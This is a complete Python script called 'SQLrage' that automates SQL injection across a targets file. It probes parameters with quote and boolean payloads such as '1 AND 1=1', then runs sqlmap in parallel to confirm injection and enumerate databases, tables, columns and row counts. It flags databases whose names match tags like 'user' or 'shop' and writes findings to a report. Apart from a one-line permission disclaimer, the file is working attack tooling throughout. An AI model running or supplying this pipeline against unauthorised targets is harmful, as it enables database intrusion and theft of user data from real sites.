#!/usr/bin/env python3
# -*- coding: utf-8 -*-
r"""
SQLrage - SQLi pipeline (minimal kit).
Only for testing systems you have permission to test.
Scope is defined by the targets file. All state lives in the state folder.

Modes:
  detect - find injectable parameters (default)
  dbs    - list all databases on vulnerable targets
  schema - databases + tables (names and row counts, no data dump)

Examples:
  py sqli.py urls.txt --sqlmap-bin fakebin\sqlmap.bat --state state
  py sqli.py urls.txt --sqlmap-bin fakebin\sqlmap.bat --state state --mode dbs --db-tags "user,shop"
  py sqli.py urls.txt --state state --verify
"""
import argparse
import hashlib
import json
import os
import re
import shlex
import subprocess
import sys
import threading
from concurrent.futures import ThreadPoolExecutor
from datetime import datetime
from pathlib import Path
from urllib.error import HTTPError
from urllib.parse import parse_qsl, urlencode, urlsplit, urlunsplit
from urllib.request import Request, urlopen

try:
    import resource
except ImportError:
    resource = None

VERSION = "1.2"
# Parameter names we accept: short, letters/digits/dot/dash only.
# This blocks weird garbage from ever reaching the command line.
PARAM_RE = re.compile(r"^[A-Za-z0-9_.\-]{1,64}$")
# Strip ANSI escape sequences (colors) from child process output.
ANSI_RE = re.compile(r"\x1b\[[0-9;?]*[A-Za-z]")
# Never store real secrets in logs: headers and tokens are masked.
SECRET_RE_HDR = re.compile(r"(?i)(authorization|cookie|x-api-key):[^\r\n]*")
SECRET_RE_KV  = re.compile(r"(?i)\b(bearer|password|token|sessionid)=[^\s&]+")
# Known SQL error signatures. If a quote probe makes the page show one
# of these, the parameter probably breaks a SQL query.
SIGS = [
    re.compile(r"(?i)sql syntax"),
    re.compile(r"(?i)you have an error in your sql"),
    re.compile(r"(?i)mysql_fetch|mysql_num_rows"),
    re.compile(r"(?i)ora-\d{5}"),
    re.compile(r"(?i)psql.*error|pg_query"),
    re.compile(r"(?i)sqlite.*error|sqlite_master"),
    re.compile(r"(?i)odbc.*driver|microsoft ole db"),
    re.compile(r"(?i)unclosed quotation|quoted string not properly terminated"),
]
# sqlmap prints database lists as "[*] name" lines.
DBLIST_RE = re.compile(r"^\[\*\]\s*(\S+)", re.M)

LOG = None


def redact(s):
    """Clean output: no ANSI codes, no secrets. Everything else stays."""
    s = ANSI_RE.sub("", str(s))
    s = SECRET_RE_HDR.sub(lambda m: m.group(1) + ": ***", s)
    s = SECRET_RE_KV.sub(lambda m: m.group(1) + "=***", s)
    return s


def log(msg):
    """Print to console AND append to the log file (with rotation)."""
    line = "[%s] %s" % (datetime.now().strftime("%H:%M:%S"), redact(msg))
    try:
        print(line, flush=True)
    except UnicodeEncodeError:
        print(line.encode("ascii", "replace").decode(), flush=True)
    if LOG:
        try:
            if LOG.tell() > 5_000_000:
                LOG.seek(0)
                LOG.truncate()
            LOG.write(line + "\n")
            LOG.flush()
        except OSError:
            pass


def clamp(v, lo, hi):
    """Keep a number inside safe limits (e.g. workers 1..16)."""
    return max(lo, min(hi, v))


def valid_url(u):
    """Only http/https with a host pass. Everything else is rejected."""
    try:
        sp = urlsplit(u)
    except ValueError:
        return False
    return sp.scheme in ("http", "https") and bool(sp.netloc) and len(sp.netloc) <= 253


def set_param(url, name, val):
    """Replace one query parameter value, keep the rest of the URL intact."""
    sp = urlsplit(url)
    q = [(k, val if k == name else v)
         for k, v in parse_qsl(sp.query, keep_blank_values=True)]
    return urlunsplit((sp.scheme, sp.netloc, sp.path, urlencode(q), sp.fragment))


def http_get(url, timeout=10):
    """Any HTTP status = host alive (even 4xx/5xx). Network error = dead."""
    try:
        r = urlopen(Request(url, headers={"User-Agent": "SQLrage/1.1"}), timeout=timeout)
        return r.status, r.read(262144), r.headers.get("Content-Type", "")
    except HTTPError as e:
        try:
            body = e.read(262144)
        except Exception:
            body = b""
        ct = e.headers.get("Content-Type", "") if e.headers else ""
        return e.code, body, ct
    except Exception:
        return None, None, None


def preflight(targets, timeout=10):
    """Check every target once before scanning: dead / blocked / alive."""
    def one(t):
        code, _, _ = http_get(t["url"], timeout)
        if code is None:
            t["status"] = "dead"
        elif code in (403, 429):
            t["status"] = "blocked"
        else:
            t["status"] = "alive"
    with ThreadPoolExecutor(max_workers=8) as ex:
        list(ex.map(one, targets))


def probe(t, timeout=10):
    """Light probes before sqlmap: quote (signatures) and boolean pair (delta).

    sig  = number of params where a quote made the page show an SQL error
    delta= number of params where '1 AND 1=1' and '1 AND 1=2' give different pages
    """
    sig = delta = 0
    for p in t["params"]:
        _, b1, _ = http_get(set_param(t["url"], p, "'"), timeout)
        if b1 and any(rx.search(b1.decode("utf-8", "replace")) for rx in SIGS):
            sig += 1
        c1, bb1, _ = http_get(set_param(t["url"], p, "1 AND 1=1"), timeout)
        c2, bb2, _ = http_get(set_param(t["url"], p, "1 AND 1=2"), timeout)
        if c1 == c2 and bb1 is not None and bb2 is not None and len(bb1) != len(bb2):
            delta += 1
    return sig, delta


def parse_urls(path, max_lines=10000, max_bytes=5 * 1024 * 1024):
    """Read the targets file. Formats:
      plain line           -> GET request with query params
      post:URL::BODY       -> POST request, params parsed from the body
      raw:FILE             -> raw HTTP request file inside the working folder
    Empty lines and lines starting with '#' are ignored.
    """
    targets, seen = [], set()
    p = Path(path)
    if not p.is_file():
        log("FATAL: targets file not found: %s" % path)
        sys.exit(1)
    if p.stat().st_size > max_bytes:
        log("FATAL: targets file larger than 5 MB")
        sys.exit(1)
    lines = p.read_text(encoding="utf-8", errors="replace").splitlines()
    if len(lines) > max_lines:
        log("FATAL: more than %d lines not accepted" % max_lines)
        sys.exit(1)
    for i, raw in enumerate(lines, 1):
        raw = raw.strip()
        if not raw or raw.startswith("#"):
            continue
        method, url, body = "GET", raw, None
        if raw.lower().startswith("post:"):
            rest = raw[5:]
            if "::" not in rest:
                log("LINE %d rejected: post: without body" % i)
                continue
            url, body = [s.strip() for s in rest.split("::", 1)]
            method = "POST"
        elif raw.lower().startswith("raw:"):
            # Only files inside the current folder are allowed (no escapes).
            fp = Path(raw[4:].strip())
            try:
                fp = fp.resolve()
                fp.relative_to(Path.cwd())
                if not fp.is_file():
                    raise OSError("not a regular file")
                data = fp.read_text(encoding="utf-8", errors="replace")
            except (OSError, ValueError) as e:
                log("LINE %d rejected: raw outside working folder (%s)" % (i, e))
                continue
            head, _, b = data.partition("\n\n")
            fl = head.splitlines()
            if fl:
                parts = fl[0].split()
                if len(parts) >= 2:
                    method = parts[0].upper()
                    url = parts[1]
            body = b or None
        if not valid_url(url):
            log("LINE %d rejected: invalid URL" % i)
            continue
        sp = urlsplit(url)
        params = [k for k, _ in parse_qsl(sp.query, keep_blank_values=True)
                  if PARAM_RE.match(k)]
        if method == "POST" and body:
            params += [k for k, _ in parse_qsl(body, keep_blank_values=True)
                       if PARAM_RE.match(k)]
        params = list(dict.fromkeys(params))
        if not params:
            continue
        # Same host+path+params = same target, deduplicate.
        key = "%s|%s|%s" % (sp.netloc, sp.path, ",".join(sorted(set(params))))
        if key in seen:
            continue
        seen.add(key)
        targets.append({"method": method, "url": url, "body": body,
                        "params": params})
    return targets


class Journal:
    """Findings journal with a hash chain: each record links to the previous
    one, so any tampering is detected by --verify. This is the resume source:
    records with status vuln/prob/clean mean 'done, do not repeat'."""

    def __init__(self, path):
        self.path = Path(path)
        self.lock = threading.Lock()
        self.prev = ""
        if self.path.exists():
            for line in self.path.read_text(encoding="utf-8", errors="replace").splitlines():
                line = line.strip()
                if not line:
                    continue
                try:
                    rec = json.loads(line)
                except ValueError:
                    log("WARNING: broken journal line skipped")
                    continue
                self.prev = rec.get("h", self.prev)
        self.fh = open(self.path, "a", encoding="utf-8")

    def _body(self, rec):
        return json.dumps({k: v for k, v in rec.items() if k not in ("h", "prev")},
                          ensure_ascii=False, sort_keys=True)

    def add(self, rec):
        with self.lock:
            body = self._body(rec)
            h = hashlib.sha256((self.prev + body).encode("utf-8")).hexdigest()[:32]
            self.fh.write(json.dumps(dict(rec, prev=self.prev, h=h),
                                     ensure_ascii=False, sort_keys=True) + "\n")
            self.fh.flush()
            self.prev = h

    def all(self):
        out = []
        for line in self.path.read_text(encoding="utf-8", errors="replace").splitlines():
            line = line.strip()
            if not line:
                continue
            try:
                out.append(json.loads(line))
            except ValueError:
                pass
        return out

    def keys(self, statuses):
        return {r.get("key", "") for r in self.all()
                if r.get("type") == "detect" and r.get("status") in statuses}


def verify_chain(path):
    """Recompute the hash chain from scratch. Any edited/removed record breaks it."""
    prev, n = "", 0
    try:
        lines = Path(path).read_text(encoding="utf-8", errors="replace").splitlines()
    except OSError:
        return False, 0
    for line in lines:
        line = line.strip()
        if not line:
            continue
        try:
            rec = json.loads(line)
        except ValueError:
            return False, n
        body = json.dumps({k: v for k, v in rec.items() if k not in ("h", "prev")},
                          ensure_ascii=False, sort_keys=True)
        h = hashlib.sha256((prev + body).encode("utf-8")).hexdigest()[:32]
        if rec.get("prev") != prev or rec.get("h") != h:
            return False, n
        prev, n = rec["h"], n + 1
    return True, n


def child_env():
    """Minimal environment for the child process: PATH and locale only."""
    keep = ("PATH", "HOME", "LANG", "LC_ALL", "LC_CTYPE", "TMPDIR", "TERM")
    return {k: os.environ[k] for k in keep if k in os.environ}


def _rlimits():
    if resource:
        resource.setrlimit(resource.RLIMIT_CPU, (900, 900))


def build_cmd(bin_path, t, state, mode, extra):
    """Build the sqlmap command line for the chosen mode.
      detect -> --dbs --tables (confirm injection + quick overview)
      dbs    -> --dbs only
      schema -> --dbs --tables --columns --count
    """
    rawdir = Path(state, "raw", hashlib.sha256((mode + t["url"]).encode()).hexdigest()[:16])
    rawdir.mkdir(parents=True, exist_ok=True)
    cmd = [bin_path, "-u", t["url"], "--batch", "--threads=4", "--timeout=10"]
    if t["method"] == "POST" and t["body"]:
        cmd += ["--data", t["body"]]
    if mode == "dbs":
        cmd += ["--dbs"]
    elif mode == "schema":
        cmd += ["--dbs", "--tables", "--columns", "--count"]
    else:
        cmd += ["--dbs", "--tables"]
    if t["params"]:
        cmd += ["-p", ",".join(t["params"])]
    if extra:
        try:
            cmd += shlex.split(extra)
        except ValueError:
            log("WARNING: --extra not parsed, skipped")
    return cmd, rawdir


def run_sqlmap(cmd, timeout):
    """Run sqlmap (or the fake), capture output. Timeout -> rc 124."""
    env = child_env()
    pre = _rlimits if resource and os.name == "posix" else None
    try:
        pr = subprocess.run(cmd, capture_output=True, timeout=timeout,
                            env=env, shell=False, preexec_fn=pre)
        return pr.returncode, pr.stdout.decode("utf-8", "replace"), pr.stderr.decode("utf-8", "replace")
    except subprocess.TimeoutExpired as e:
        out = (e.stdout or b"").decode("utf-8", "replace")
        return 124, out, ""
    except OSError as e:
        return 127, "", str(e)


def parse_out(text):
    """Extract from sqlmap output:
      verdict (vuln/prob/None), DBMS name, database list, schema (db -> table -> rows).
    """
    if "is vulnerable" in text:
        v = "vuln"
    elif "might be injectable" in text:
        v = "prob"
    else:
        v = None
    m = re.search(r"back-end DBMS:\s*(.+)", text)
    dbms = m.group(1).strip() if m else None
    dbs = list(dict.fromkeys(DBLIST_RE.findall(text)))
    schema = {}
    for m in re.finditer(r"^Database:\s*(\S+)", text, re.M):
        schema.setdefault(m.group(1), {})
    for m in re.finditer(r"^Table:\s*([\w.\-]+?)(?:\s+\[(\d+) entries\])?\s*$", text, re.M):
        full, cnt = m.group(1), m.group(2)
        db, _, tb = full.rpartition(".")
        if db not in schema:
            schema.setdefault(db, {})
        schema[db][tb] = {"count": int(cnt) if cnt else None}
    return v, dbms, dbs, schema


def work_target(t, args, state, journal, tags):
    """Full cycle for one target: probe -> sqlmap -> verdict -> journal."""
    # The key includes the mode, so detect/dbs/schema have separate
    # resume: switching modes re-scans instead of saying 'already done'.
    key = "%s|%s|%s" % (args.mode, t["method"], t["url"])
    if t["method"] == "GET":
        sig, delta = probe(t)
        log("PROBE: sig=%d delta=%d -> %s" % (sig, delta, t["url"]))
        if sig > 0 and delta == 0:
            # Weak signal: we still scan, just note it in the log.
            log("NOTE: weak signal (sig>0, delta==0), still scanning")
    cmd, rawdir = build_cmd(args.sqlmap_bin, t, state, args.mode, args.extra)
    log("SQLMAP: %s" % " ".join(shlex.quote(c) for c in cmd))
    rc, out, err = run_sqlmap(cmd, args.timeout)
    (rawdir / "last.log").write_text(
        redact(out + "\n---STDERR---\n" + err), encoding="utf-8")
    if rc != 0 and "is vulnerable" not in out and "might be injectable" not in out:
        log("SQLMAP ERROR (rc=%d): %s" % (rc, redact((err.strip() or out.strip())[:200])))
        journal.add({"type": "detect", "key": key, "mode": args.mode,
                     "method": t["method"], "url": t["url"],
                     "status": "error", "rc": rc})
        return "error"
    v, dbms, dbs, schema = parse_out(out)
    status = v or ("error" if rc != 0 else "clean")
    rec = {"type": "detect", "key": key, "mode": args.mode,
           "method": t["method"], "url": t["url"],
           "status": status, "dbms": dbms}
    if dbs:
        rec["dbs"] = dbs
        log("DBS FOUND: %d -> %s" % (len(dbs), ", ".join(dbs)))
        for tag in tags:
            for db in dbs:
                if tag in db.lower():
                    log("DB MATCH [tag=%s]: %s" % (tag, db))
    if schema:
        rec["schema"] = schema
    journal.add(rec)
    log("VERDICT: %s -> %s" % (status, t["url"]))
    return status


def write_report(state, recs):
    """Human-readable report.md from all journal records."""
    lines = ["# SQLrage Report", "",
             "Generated: %s" % datetime.now().isoformat(timespec="seconds"), ""]
    has_any = False
    for r in recs:
        if r.get("type") != "detect":
            continue
        has_any = True
        extra = (" (DBMS: %s)" % r["dbms"]) if r.get("dbms") else ""
        lines.append("- **%s** - [%s] %s%s" % (r.get("url", "?"),
                     r.get("mode", "detect"), r.get("status", "?"), extra))
        for db in r.get("dbs") or []:
            lines.append("  - DB: `%s`" % db)
        sch = r.get("schema") or {}
        for db, tbls in sch.items():
            lines.append("  - Database `%s`: %d table(s)" % (db, len(tbls)))
            for tb, meta in list(tbls.items())[:10]:
                cnt = meta.get("count") if isinstance(meta, dict) else meta
                tail = (", rows: %s" % cnt) if cnt is not None else ""
                lines.append("    - `%s`%s" % (tb, tail))
    if not has_any:
        lines.append("No findings.")
    p = Path(state, "report.md")
    p.write_text("\n".join(lines) + "\n", encoding="utf-8")
    return p


def main(argv=None):
    global LOG
    try:
        sys.stdout.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass
    ap = argparse.ArgumentParser(description="SQLrage - SQLi pipeline (minimal kit)")
    ap.add_argument("urls", help="targets file")
    ap.add_argument("--state", default="state")
    ap.add_argument("--sqlmap-bin", default="sqlmap")
    ap.add_argument("--mode", choices=("detect", "dbs", "schema"), default="detect",
                    help="detect: find injections; dbs: list databases; schema: dbs+tables")
    ap.add_argument("--db-tags", default=None,
                    help='comma-separated tags, e.g. "user,auth,shop"')
    ap.add_argument("-w", "--workers", type=int, default=4)
    ap.add_argument("--timeout", type=int, default=600)
    ap.add_argument("--extra", default=None)
    ap.add_argument("--dry-run", action="store_true")
    ap.add_argument("--verify", action="store_true")
    args = ap.parse_args(argv)
    tags = [s.strip().lower() for s in (args.db_tags or "").split(",") if s.strip()]

    state = Path(args.state)
    if args.verify:
        ok, n = verify_chain(state / "findings.jsonl")
        print(("Chain intact: %d records" % n) if ok else "CHAIN BROKEN (journal missing or tampered)")
        return 0 if ok else 1

    if args.dry_run:
        for t in parse_urls(args.urls):
            print("PLAN: [%s] %s %s params=%s" % (args.mode, t["method"], t["url"], ",".join(t["params"])))
        return 0

    state.mkdir(parents=True, exist_ok=True)
    try:
        os.chmod(state, 0o700)
    except OSError:
        pass
    LOG = open(state / "pipeline.log", "a", encoding="utf-8")

    targets = parse_urls(args.urls)
    log("Targets: %d | mode: %s" % (len(targets), args.mode))
    preflight(targets)

    journal = Journal(state / "findings.jsonl")
    done = journal.keys(("vuln", "prob", "clean"))
    todo = []
    for t in targets:
        if t["status"] == "dead":
            log("UNREACHABLE: %s" % t["url"])
        elif t["status"] == "blocked":
            log("WAF/blocked: %s" % t["url"])
        elif "%s|%s|%s" % (args.mode, t["method"], t["url"]) in done:
            log("RESUME: done earlier (%s): %s" % (args.mode, t["url"]))
        else:
            todo.append(t)

    workers = clamp(args.workers, 1, 16)
    if workers > 1 and len(todo) > 1:
        with ThreadPoolExecutor(max_workers=workers) as ex:
            list(ex.map(lambda t: work_target(t, args, state, journal, tags), todo))
    else:
        for t in todo:
            work_target(t, args, state, journal, tags)

    vulns = sum(1 for r in journal.all()
                if r.get("type") == "detect" and r.get("status") == "vuln")
    errors = sum(1 for r in journal.all()
                 if r.get("type") == "detect" and r.get("status") == "error")
    all_dbs = set()
    for r in journal.all():
        all_dbs.update(r.get("dbs") or [])
    write_report(state, journal.all())
    log("TOTAL: targets=%d vuln=%d errors=%d dbs=%d" % (len(targets), vulns, errors, len(all_dbs)))
    return 2 if vulns else (1 if errors else 0)


if __name__ == "__main__":
    try:
        sys.exit(main())
    except KeyboardInterrupt:
        print("Interrupted.", file=sys.stderr)
        sys.exit(130)
